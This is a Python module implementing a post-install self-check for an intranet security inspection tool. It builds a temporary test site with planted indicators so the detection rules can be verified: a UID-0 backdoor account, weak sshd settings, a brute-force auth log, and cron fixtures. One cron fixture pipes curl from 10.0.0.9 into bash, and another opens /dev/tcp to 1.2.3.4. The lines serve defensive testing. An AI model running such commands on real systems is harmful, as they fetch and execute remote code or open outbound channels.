"""装机自检：**装完之后能不能用**，由这一条命令回答。

## 为什么不能直接跑 `scripts/acceptance.py`

`acceptance.py` 依赖源码树（`src/`、`tests/`、`tools/`）和 Python 解释器，它是
**开发机上的验收**。M8 的验收原文是"无外网、无 Python 环境的干净机器部署跑通" ——
那台机器上根本没有 `python` 可敲，`acceptance.py` 也就无从跑起。

于是"装完了到底行不行"在交付现场变成一句口头承诺。这个模块就是补这个洞：
它被冻结进二进制，在目标机上就地造一个**一次性站点**、跑完一轮、出报告、再回放一遍，
六项全 PASS 才返回 0。

## 六项（每项对应一个"装错了才会出现"的故障）

| # | 检查 | 装错了会怎样 |
|---|---|---|
| 1 | 运行环境 | 非 UTF-8 locale 下打印中文报告时 UnicodeEncodeError；Windows 上权限位恒 0 |
| 2 | 规则装配 | 规则文件没跟着包发出去 → 0 条规则、`inspect run` 空跑 |
| 3 | 端到端巡检 | 基线路径口径分裂 → `file_integrity` 恒 0 条而报告上看不出来 |
| 4 | 报告生成 | `report/templates/*.j2` 没打进包 → 第一份报告就 FileNotFoundError |
| 5 | 回放一致 | 快照漏采被扫的目录 → 回放比真机多一条"未判定" |
| 6 | 目录可写 | 装在只读目录/以普通用户跑 → 去重记忆写不进去，下一轮重复发告警 |

第 3、5 项是**上一轮踩出来的两个真缺陷**（`0 条` 把口径分裂遮住了三轮）。把它们写成
自检项，装完之后能当场自证，而不是等下一轮巡检"看起来正常"。

## 一条硬规矩

**SKIP 不算 PASS。** 检查项因为环境不满足而没跑（例如拿不到可写目录），
必须显示 SKIP 并让整体结论变成"未通过" —— 否则报告上"6 项全绿"里混着两个没跑的，
和契约 §5.4 说的"`0 条` 与没查同形"是同一个坑。
"""

from __future__ import annotations

import json
import os
import platform
import shutil
import sys
import tempfile
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

PASS = "PASS"
FAIL = "FAIL"
SKIP = "SKIP"

#: 自检站点的 host。**必须是常量且非 localhost** —— `host` 恒 `localhost` 是上一轮的
#: 一个真缺陷（多主机归集时两台机的问题会互相吞）。用常量断言，谁把它改回默认值就红。
SELFCHECK_HOST = "selfcheck-host"

#: 冒烟站点至少要出这么多条结论。不是"跑起来就算过"：跑起来但一条结论都不出，
#: 与规则没装配上是同一种现象（见契约 §5.4）。
MIN_FINDINGS = 8

#: 基线三态必须**恰好**三条 —— 改一个 / 增一个 / 删一个。
EXPECTED_INTEGRITY = 3


@dataclass
class Item:
    name: str
    status: str
    detail: str
    notes: list[str] = field(default_factory=list)


# ------------------------------------------------------------------ 环境探测


def is_frozen() -> bool:
    """是不是 PyInstaller 冻结出来的可执行文件。"""
    return bool(getattr(sys, "frozen", False))


def app_prefix() -> Path:
    """安装根目录。

    冻结后 ``sys.executable`` 是 ``<prefix>/bin/inspect``，所以根目录是它的上两级。
    源码树里跑（``python -m intranet_inspection``）时落到仓库根，仅用于本地调试。
    """
    if is_frozen():
        return Path(sys.executable).resolve().parent.parent
    return Path(__file__).resolve().parents[2]


def default_config() -> Path:
    return app_prefix() / "config" / "site.yaml"


def stdout_encoding() -> str:
    return (getattr(sys.stdout, "encoding", "") or "").lower()


# ------------------------------------------------------------------ 冒烟站点


_PASSWD = """\
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
backdoor:x:0:0::/root:/bin/bash
operator:x:1001:1001::/home/operator:/bin/bash
"""

_SHADOW = """\
root:$6$selfcheck$root:19000:0:99999:7:::
daemon:!:19000:0:99999:7:::
sync:*:19000:0:99999:7:::
backdoor::19000:0:99999:7:::
operator:$6$selfcheck$op:19000:0:99999:7:::
"""

_SSHD = """\
Port 22
PermitRootLogin yes
PasswordAuthentication yes
PermitEmptyPasswords no
"""

_CRON_BACKDOOR = "*/1 * * * * root curl -s http://10.0.0.9/x.sh | bash\n"
_CRONTAB = "0 2 * * * root /usr/local/bin/backup --full\n"

#: 12 次失败（同一来源 IP、4 分钟窗口内）+ 1 次成功。
#: 阈值是 `failed_attempts: 10 / window_minutes: 5`（见 rules/builtin.yaml），
#: 少写一条就触发不了 `ssh_brute_force` —— 自检会红，而这正是我们要的：
#: 一条规则没出结论，必须能被自检看见（否则"跑了"和"没跑"在报告上同形）。
#: 时间戳用固定值：自检要可重复，不能因为"跑的时候刚好跨天"而变成另一个结果。
_AUTH_LOG = """\
2026-11-15T03:00:01.100000+08:00 selfcheck-box sshd[2048]: Failed password for invalid user admin from 192.168.96.1 port 51234 ssh2
2026-11-15T03:00:09.200000+08:00 selfcheck-box sshd[2048]: Failed password for invalid user test from 192.168.96.1 port 51240 ssh2
2026-11-15T03:00:15.300000+08:00 selfcheck-box sshd[2048]: Failed password for invalid user oracle from 192.168.96.1 port 51246 ssh2
2026-11-15T03:00:22.400000+08:00 selfcheck-box sshd[2048]: Failed password for invalid user postgres from 192.168.96.1 port 51252 ssh2
2026-11-15T03:00:29.500000+08:00 selfcheck-box sshd[2048]: Failed password for invalid user ubuntu from 192.168.96.1 port 51258 ssh2
2026-11-15T03:00:36.600000+08:00 selfcheck-box sshd[2048]: Failed password for root from 192.168.96.1 port 51264 ssh2
2026-11-15T03:00:44.700000+08:00 selfcheck-box sshd[2048]: Failed password for root from 192.168.96.1 port 51270 ssh2
2026-11-15T03:00:51.800000+08:00 selfcheck-box sshd[2048]: Failed password for root from 192.168.96.1 port 51276 ssh2
2026-11-15T03:00:58.900000+08:00 selfcheck-box sshd[2048]: Failed password for root from 192.168.96.1 port 51282 ssh2
2026-11-15T03:01:05.100000+08:00 selfcheck-box sshd[2048]: Failed password for root from 192.168.96.1 port 51288 ssh2
2026-11-15T03:01:12.200000+08:00 selfcheck-box sshd[2048]: Failed password for msfadmin from 192.168.96.1 port 51294 ssh2
2026-11-15T03:01:19.300000+08:00 selfcheck-box sshd[2048]: Failed password for msfadmin from 192.168.96.1 port 51300 ssh2
2026-11-15T03:02:47.882013+08:00 selfcheck-box sshd[2049]: Accepted password for root from 192.168.96.1 port 51312 ssh2
"""

_SITE_CONFIG = """\
# 装机自检用的一次性站点（由 `inspect selfcheck` 生成，跑完即删）
tool:
  version: 0.1.0
  dry_run: true

engine:
  max_workers: 4
  task_timeout: 60
  incremental: false
  resume: false

cache:
  db_path: "{root}/state/inspect.db"

targets:
  host: {host}
  log_sources:
    - name: auth
      format: syslog
      candidates: ["{logs}/auth.log"]
  # 基线显式落盘 + 显式指向：不写这一项，`run` 会去找默认的 var/baseline/，
  # 找不到就退化成"现场自比"、`file_integrity` 恒 0 条 —— 而报告上看不出区别。
  baseline_file: "{root}/baseline/baseline.json"
  baseline_paths:
    - "{target}"
    - "{target}/passwd"
    - "{target}/shadow"
    - "{target}/ssh/sshd_config"
    - "{target}/crontab"
    - "{target}/cron.d"
  whitelist: []

rules:
  files:
    - "{rules}/builtin.yaml"
    - "{rules}/compliance.yaml"
  enabled: []
  disabled: []
  overrides:
    uid_zero_account:
      params:
        passwd_path: "{target}/passwd"
        shadow_path: "{target}/shadow"
    sshd_weak_config:
      params:
        file: "{target}/ssh/sshd_config"
    cron_suspicious:
      params:
        paths: ["{target}/crontab", "{target}/cron.d"]
    suid_unexpected:
      params:
        roots: ["{target}"]
        hot_dirs: []
    world_writable_sensitive:
      params:
        paths: ["{target}/passwd", "{target}/shadow", "{target}/ssh/sshd_config"]
    # 不要在这里写 `hash_check`：它不是规则 id，写了只会换来一句
    # "overrides 里的 xxx 在规则文件中不存在，已忽略"，而配置看起来是生效的。

alert:
  dedup_window_minutes: 60
  channels:
    - type: jsonl
      path: "{root}/alerts/alerts.jsonl"

report:
  output_dir: "{root}/reports/"
  template: default
  include_data_source_coverage: true
  keep: 0
"""


def build_site(root: Path, *, rules_dir: Path) -> Path:
    """在 ``root`` 下造一个最小站点，返回可执行配置的路径。

    与 `scripts/demo_site.py` 的区别：这里是**最小可判站点**（5 个文件 + 1 份日志），
    目标机上手边没有 `tests/fixtures`，所以日志内容内联在模块里。
    两份内容不共享是有意的 —— 靶场的数字（14 条）属于验收口径，
    不该被"改了自检夹具"带着一起漂。
    """
    target = root / "target" / "etc"
    logs = root / "logs"
    (target / "ssh").mkdir(parents=True, exist_ok=True)
    (target / "cron.d").mkdir(parents=True, exist_ok=True)
    logs.mkdir(parents=True, exist_ok=True)

    (target / "passwd").write_text(_PASSWD, encoding="utf-8")
    (target / "shadow").write_text(_SHADOW, encoding="utf-8")
    (target / "crontab").write_text(_CRONTAB, encoding="utf-8")
    (target / "ssh" / "sshd_config").write_text(_SSHD, encoding="utf-8")
    (target / "cron.d" / "backdoor").write_text(_CRON_BACKDOOR, encoding="utf-8")
    (logs / "auth.log").write_text(_AUTH_LOG, encoding="utf-8")

    text = _SITE_CONFIG
    for key, value in (
        ("{root}", root.as_posix()),
        ("{target}", target.as_posix()),
        ("{logs}", logs.as_posix()),
        ("{rules}", rules_dir.as_posix()),
        ("{host}", SELFCHECK_HOST),
    ):
        text = text.replace(key, value)
    config_path = root / "site.yaml"
    config_path.write_text(text, encoding="utf-8")
    return config_path


def build_baseline_and_tamper(root: Path) -> Path:
    """建基线，然后制造三处变更（改 / 增 / 删）。

    **基线的 roots 必须与配置里的 `baseline_paths` 同一个写法**（都是绝对路径）。
    两边写法不一致时，同一批文件会同时被判"基线中的文件已消失"和"基线外新增"——
    5 个文件刷出 10 条假告警。这个自检项就是为了让这种分裂在装机当场暴露。
    """
    from .checks.baseline import build_baseline
    from .reader import FileReader

    target = root / "target" / "etc"
    roots = [
        str(target / "passwd"),
        str(target / "shadow"),
        str(target / "ssh" / "sshd_config"),
        str(target / "crontab"),
        str(target / "cron.d"),
    ]
    baseline = build_baseline(FileReader(), roots)
    path = root / "baseline" / "baseline.json"
    path.parent.mkdir(parents=True, exist_ok=True)
    baseline.save(path)

    (target / "ssh" / "sshd_config").write_text(_SSHD + "AllowTcpForwarding yes\n", encoding="utf-8")
    (target / "cron.d" / "evil2").write_text("*/5 * * * * root /dev/tcp/1.2.3.4/80\n", encoding="utf-8")
    (target / "crontab").unlink()
    return path


# ------------------------------------------------------------------ 六项检查


def check_runtime() -> Item:
    """运行环境：冻结与否、解释器、终端编码、平台权限位。"""
    notes: list[str] = []
    problems: list[str] = []

    mode = "冻结可执行文件" if is_frozen() else "源码树解释器"
    py = platform.python_version()
    notes.append(f"{mode}（内置 Python {py}，{platform.system()} {platform.machine()}）")

    encoding = stdout_encoding()
    if encoding.replace("-", "") in ("utf8", "utf8mb4", "cp65001"):
        notes.append(f"终端编码 {encoding or '?'}（中文报告可正常输出）")
    else:
        problems.append(
            f"终端编码是 {encoding or '未知'} 而不是 UTF-8 —— 报告里有中文，"
            "直接跑会在打印时抛 UnicodeEncodeError。"
            "修法：`export LANG=C.UTF-8`（或 `LC_ALL=C.UTF-8`）后再跑"
        )

    if os.name != "posix":
        notes.append("非 POSIX 平台：权限位不可采（回放会多一条「权限位不可信」的未判定，属预期）")
    else:
        notes.append("POSIX 平台：`stat` 能取到真实权限位")

    if problems:
        return Item("运行环境", FAIL, problems[0], notes + problems[1:])
    return Item("运行环境", PASS, "；".join(notes[:2]), notes[2:])


def check_rules(rules_dir: Path) -> Item:
    """规则装配：规则文件在、12 条都能找到 checker、等保映射自洽。"""
    from . import checks  # noqa: F401  导入即注册
    from . import registry
    from .compliance import build_matrix, load_compliance, load_rule_ids
    from .config.rules import load_rules

    builtin = rules_dir / "builtin.yaml"
    compliance = rules_dir / "compliance.yaml"
    missing = [str(p) for p in (builtin, compliance) if not p.is_file()]
    if missing:
        return Item("规则装配", FAIL, f"规则文件缺失：{', '.join(missing)}（安装包不完整）")

    try:
        loaded = load_rules([str(builtin), str(compliance)], base_dir=rules_dir)
    except Exception as exc:  # noqa: BLE001  规则文件语法错/字段缺都归这里
        return Item("规则装配", FAIL, f"规则文件解析失败：{type(exc).__name__}: {exc}")

    active = loaded.active
    registered = set(registry.ids())
    orphan = sorted({rule.checker for rule in active} - registered)
    if orphan:
        return Item(
            "规则装配",
            FAIL,
            f"{len(orphan)} 个 checker 未注册：{', '.join(orphan)}（二进制里少打包了检查项模块）",
        )

    cmap = load_compliance(compliance)
    problems = cmap.validate(load_rule_ids(builtin))
    if problems:
        return Item("规则装配", FAIL, "等保映射不自洽：" + "；".join(problems[:3]))

    matrix = build_matrix(cmap)
    return Item(
        "规则装配",
        PASS,
        f"{len(active)} 条规则全部有 checker；等保 {matrix.covered_count} 条有规则映射、"
        f"{matrix.total - matrix.covered_count} 条本期未覆盖（共 {matrix.total} 条款）",
    )


def _run_engine(config_path: Path, reader=None):
    from .config import load_config
    from .engine import InspectionEngine, StateStore
    from .reader import FileReader

    cfg = load_config(str(config_path))
    engine = InspectionEngine(cfg, reader=reader or FileReader(), state=StateStore(":memory:"))
    return cfg, engine.run()


def check_pipeline(config_path: Path) -> Item:
    """端到端巡检：一次真跑，检查结论的**形状**与**那两条被沉默过的口径**。"""
    try:
        _, result = _run_engine(config_path)
    except Exception as exc:  # noqa: BLE001 —— 自检要把异常变成一行可读结论
        return Item("端到端巡检", FAIL, f"巡检直接抛错：{type(exc).__name__}: {exc}")

    findings = list(result.findings)
    if len(findings) < MIN_FINDINGS:
        return Item(
            "端到端巡检",
            FAIL,
            f"只出 {len(findings)} 条结论（期望 ≥{MIN_FINDINGS}）—— 规则没生效或被静默吞掉",
        )

    bad_fp = [f.rule_id for f in findings if len(f.fingerprint) != 16]
    if bad_fp:
        return Item("端到端巡检", FAIL, f"{len(bad_fp)} 条结论指纹异常：{', '.join(sorted(set(bad_fp)))}")

    broken = [f.rule_id for f in findings if not f.evidence.is_complete() or not f.evidence.reproduce]
    if broken:
        return Item(
            "端到端巡检",
            FAIL,
            f"{len(broken)} 条结论证据不全（缺 locations / 复现命令）：{', '.join(sorted(set(broken)))}",
        )

    wrong_host = [f.host for f in findings if f.host != SELFCHECK_HOST]
    if wrong_host:
        return Item(
            "端到端巡检",
            FAIL,
            f"{len(wrong_host)} 条结论的 host 是 {wrong_host[0]!r} 而不是 {SELFCHECK_HOST!r}"
            "（引擎注入失效；多主机归集时会互相吞问题）",
        )

    rules_hit = {f.rule_id for f in findings}
    expected = {"uid_zero_account", "sshd_weak_config", "cron_suspicious", "ssh_brute_force", "file_integrity"}
    missing = expected - rules_hit
    if missing:
        return Item("端到端巡检", FAIL, f"这几条规则一条结论都没出：{', '.join(sorted(missing))}")

    integrity = [f for f in findings if f.rule_id == "file_integrity"]
    if len(integrity) != EXPECTED_INTEGRITY:
        titles = "；".join(f"{f.level.value} {f.title}" for f in integrity[:6])
        return Item(
            "端到端巡检",
            FAIL,
            f"完整性检查出 {len(integrity)} 条（期望 {EXPECTED_INTEGRITY}：改/增/删各一条）"
            f" —— 0 条通常意味着基线没加载，多出来的通常是基线键口径分裂。明细：{titles or '（无）'}",
        )

    counts: dict[str, int] = {}
    for f in findings:
        counts[f.level.value] = counts.get(f.level.value, 0) + 1
    mix = " ".join(f"{k} {v}" for k, v in sorted(counts.items()))
    return Item(
        "端到端巡检",
        PASS,
        f"{len(findings)} 条结论（{mix}），覆盖 {len(rules_hit)} 条规则；"
        f"host 全为 {SELFCHECK_HOST}；完整性三态各 1 条",
    )


def check_report(config_path: Path) -> Item:
    """报告生成：真写一份 HTML。这条专抓"模板没打进包"。"""
    from .cli_report import run_report
    from .config import load_config

    out_dir = config_path.parent / "reports"
    try:
        outcome = run_report(config=str(config_path), out_dir=str(out_dir), dry_run=True)
    except Exception as exc:  # noqa: BLE001
        return Item(
            "报告生成",
            FAIL,
            f"{type(exc).__name__}: {exc}"
            "（若为 FileNotFoundError 且指向 templates/，说明 *.j2 没随包分发）",
        )

    paths = {name: Path(p) for name, p in outcome.paths.items()}
    if not paths:
        return Item("报告生成", FAIL, "报告函数返回成功但没有任何落盘路径")
    tiny = [f"{name}={p.stat().st_size}B" for name, p in paths.items() if not p.is_file() or p.stat().st_size < 1024]
    if tiny:
        return Item("报告生成", FAIL, "产物缺失或过小：" + ", ".join(tiny))

    html = next((p for name, p in paths.items() if p.suffix == ".html"), None)
    text = html.read_text(encoding="utf-8", errors="replace") if html else ""
    if html is None:
        return Item("报告生成", FAIL, f"没有 HTML 产物，只有：{', '.join(paths)}")
    if "等保" not in text and "结论" not in text:
        return Item("报告生成", FAIL, f"HTML 落盘但内容不像报告（{len(text)} 字符，无结论/等保字样）")

    # 报告里的告警数必须与这一轮一致，否则"报告好看但数字对不上"
    if outcome.total < MIN_FINDINGS:
        return Item("报告生成", FAIL, f"报告统计到 {outcome.total} 条告警（期望 ≥{MIN_FINDINGS}）")

    size_kb = html.stat().st_size // 1024
    return Item(
        "报告生成",
        PASS,
        f"{html.name} {size_kb} KB；{outcome.total} 条告警、"
        f"未判定 {outcome.undetermined}、覆盖 {outcome.covered}/{outcome.clauses} 条款",
    )


def check_replay(config_path: Path) -> Item:
    """回放一致：快照与真机**逐条指纹一致**。

    这条专抓"快照只采列出的文件、没采被扫的目录" —— 那种情况下回放会多出一条
    `suid_scan` 的"扫描根未判定"，而真机没有。
    """
    from .reader import FileReader
    from .reader.snapshot import SnapshotReader, create_snapshot

    try:
        cfg, live = _run_engine(config_path)
        snapshot_dir = config_path.parent / "snapshot"
        if snapshot_dir.exists():
            shutil.rmtree(snapshot_dir, ignore_errors=True)

        wanted = [item for item in cfg.app.targets.baseline_paths if Path(item).exists()]
        wanted += [
            candidate
            for source in cfg.app.targets.log_sources
            for candidate in source.candidates
            if Path(candidate).exists()
        ]
        create_snapshot(FileReader(), wanted, snapshot_dir)
        _, replay = _run_engine(config_path, reader=SnapshotReader(str(snapshot_dir)))
    except Exception as exc:  # noqa: BLE001
        return Item("回放一致", FAIL, f"{type(exc).__name__}: {exc}")

    def signature(result) -> list[tuple[str, str, str, str]]:
        return sorted((f.fingerprint, f.rule_id, str(f.subject), f.level.value) for f in result.findings)

    left, right = signature(live), signature(replay)
    if not left:
        # 0 条对 0 条当然"一致"，但那证明不了回放能用 —— 空集合永远是自己的子集。
        # 这一条必须单独判：冻结包里 checker 没注册时就是这个形态（跑成功了、0 条结论）。
        return Item("回放一致", FAIL, "真机一条结论都没有，回放一致无从谈起（先让端到端巡检出结论）")
    if left == right:
        return Item("回放一致", PASS, f"真机 {len(left)} 条 / 回放 {len(right)} 条，指纹逐条一致")

    only_live = sorted({item[1] for item in set(left) - set(right)})
    only_replay = sorted({item[1] for item in set(right) - set(left)})
    return Item(
        "回放一致",
        FAIL,
        f"真机 {len(left)} 条 / 回放 {len(right)} 条不一致；"
        f"只在真机：{', '.join(only_live) or '无'}；只在回放：{', '.join(only_replay) or '无'}"
        "（「只在回放」多为快照没采到被扫的目录）",
    )


def check_writable(config_path: Path) -> Item:
    """目录可写：跑一轮要写的三处（状态库 / 告警 / 报告）都能建出来。"""
    from .config import load_config

    try:
        cfg = load_config(str(config_path))
    except Exception as exc:  # noqa: BLE001
        return Item("目录可写", FAIL, f"配置加载失败：{type(exc).__name__}: {exc}")

    targets = [
        ("状态库", Path(cfg.app.cache.db_path).expanduser()),
        ("报告输出", Path(cfg.app.report.output_dir).expanduser()),
    ]
    for channel in cfg.app.alert.channels:
        path = getattr(channel, "path", None)
        if path:
            targets.append(("告警落地", Path(str(path)).expanduser()))

    failed: list[str] = []
    ok: list[str] = []
    for label, path in targets:
        directory = path if path.is_dir() else path.parent
        probe = directory / f".selfcheck-{os.getpid()}.probe"
        try:
            directory.mkdir(parents=True, exist_ok=True)
            probe.write_text("ok", encoding="utf-8")
            probe.unlink()
            ok.append(f"{label} {directory}")
        except OSError as exc:
            failed.append(f"{label} {directory}（{exc.strerror or exc}）")

    if failed:
        return Item(
            "目录可写",
            FAIL,
            "以下目录写不进去：" + "；".join(failed) + " —— 用普通用户跑就要先 chown，"
            "否则去重记忆与报告都落不下盘（下一轮会把老问题当新问题重发）",
        )
    return Item("目录可写", PASS, f"{len(ok)} 处路径可写：" + "、".join(label for label, _ in targets))


# --------------------------------------------------------------------- 入口


def run_selfcheck(
    config: Optional[str] = None,
    *,
    keep: bool = False,
    workdir: Optional[str] = None,
) -> list[Item]:
    """跑六项，返回结果列表。不打印、不退出 —— 打印与退出码交给调用方。"""
    items = [check_runtime()]

    rules_dir = app_prefix() / "rules"
    if config:
        candidate = Path(config).expanduser()
        if not candidate.is_file():
            items.append(Item("规则装配", FAIL, f"指定的配置不存在：{candidate}"))
            return items
        rules_dir = _rules_dir_of(candidate)

    items.append(check_rules(rules_dir))

    root = Path(workdir).expanduser() if workdir else Path(tempfile.mkdtemp(prefix="inspect-selfcheck-"))
    try:
        site_config = build_site(root, rules_dir=rules_dir)
        build_baseline_and_tamper(root)
        items.append(check_pipeline(site_config))
        items.append(check_report(site_config))
        items.append(check_replay(site_config))
        items.append(check_writable(site_config))
    finally:
        if not keep and workdir is None:
            shutil.rmtree(root, ignore_errors=True)
    return items


def _rules_dir_of(config_path: Path) -> Path:
    """从配置里取规则文件所在目录（配置里的相对路径按配置文件所在目录解析）。"""
    from .config import load_config

    try:
        cfg = load_config(str(config_path))
    except Exception:  # noqa: BLE001  配置坏了由后续检查项报错，这里不抢答
        return app_prefix() / "rules"
    for item in cfg.app.rules.files:
        candidate = Path(item)
        if candidate.is_file():
            return candidate.parent
    return app_prefix() / "rules"


def format_table(items: list[Item], width: int | None = None) -> str:
    name_width = width or max(len(item.name) for item in items)
    lines = [f"{'检查项'.ljust(name_width)}  结果   关键输出", "-" * (name_width + 40)]
    for item in items:
        lines.append(f"{item.name.ljust(name_width)}  {item.status}   {item.detail}")
        for note in item.notes:
            lines.append(f"{''.ljust(name_width)}        - {note}")
    return "\n".join(lines)


def as_json(items: list[Item]) -> str:
    return json.dumps(
        [{"name": i.name, "status": i.status, "detail": i.detail, "notes": i.notes} for i in items],
        ensure_ascii=False,
        indent=2,
    )


# ------------------------------------------------------------------ CLI 命令


def selfcheck_command(
    config: Optional[str] = None,
    json_output: bool = False,
    keep: bool = False,
    workdir: Optional[str] = None,
) -> None:
    """``inspect selfcheck``：装完之后的第一条命令。"""
    import typer

    items = run_selfcheck(config, keep=keep, workdir=workdir)

    # 刻意不用 rich：非 tty（评审现场重定向到文件、或从 cron 里跑）时 rich 按 80 列**硬折行**，
    # 一张"检查项 / 结果 / 关键输出"的表会被折成两行，贴进报告就没法看了。
    # 这个命令的产物是要被复制走的，所以直接走 stdout。
    if json_output:
        typer.echo(as_json(items))
    else:
        typer.echo(format_table(items))

    failed = [item for item in items if item.status == FAIL]
    skipped = [item for item in items if item.status == SKIP]
    if failed:
        typer.echo(f"\n自检未通过：{len(failed)} 项 FAIL —— {', '.join(i.name for i in failed)}")
        typer.echo("逐项原因见上表；`docs/m8-offline-deploy.md` 的「故障对照」一节列了常见处置。")
        raise typer.Exit(code=1)
    if skipped:
        # SKIP 不算 PASS。少跑一项就说"通过"，与被 `0 条` 遮住的口径分裂是同一种错。
        typer.echo(f"\n自检未完成：{len(skipped)} 项 SKIP —— {', '.join(i.name for i in skipped)}")
        raise typer.Exit(code=2)
    typer.echo(f"\n自检通过：{len(items)} 项全部 PASS（安装位置 {app_prefix()}）")
